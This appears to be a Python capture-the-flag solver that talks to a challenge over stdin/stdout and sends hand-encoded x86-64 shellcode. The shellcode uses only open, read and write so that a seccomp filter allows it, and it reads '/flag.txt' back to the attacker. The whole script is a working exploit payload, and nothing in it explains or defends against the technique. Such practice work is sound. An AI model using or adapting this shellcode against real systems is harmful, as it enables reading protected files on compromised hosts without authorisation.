# stdin/stdout pipe solver (no pwntools). ORW shellcode: seccomp allows read/write/open/openat.
import os, sys, struct
body = (
 bytes.fromhex("48c7c79cffffff")+bytes.fromhex("31d2")+bytes.fromhex("b801010000")+bytes.fromhex("0f05")  # openat(-100,path,0) (rsi set below)
 +bytes.fromhex("4889c7")+bytes.fromhex("4889e6")+bytes.fromhex("ba00010000")+bytes.fromhex("31c0")+bytes.fromhex("0f05")  # read(fd,rsp,0x100)
 +bytes.fromhex("4889c2")+bytes.fromhex("bf01000000")+bytes.fromhex("4889e6")+bytes.fromhex("b801000000")+bytes.fromhex("0f05")  # write(1,rsp,n)
 +bytes.fromhex("ebfe"))
lea = b"\x48\x8d\x35" + struct.pack("<i", len(body))   # lea rsi,[rip+len(body)] -> path right after body
sc = lea + body + b"/flag.txt\x00"
buf = b""
while b"paca?" not in buf:
    d = os.read(0, 4096)
    if not d: break
    buf += d
os.write(1, sc)
out = b""
while True:
    d = os.read(0, 4096)
    if not d: break
    out += d
    if b"}" in out: break
sys.stderr.write(out.decode(errors="replace") + "\n")
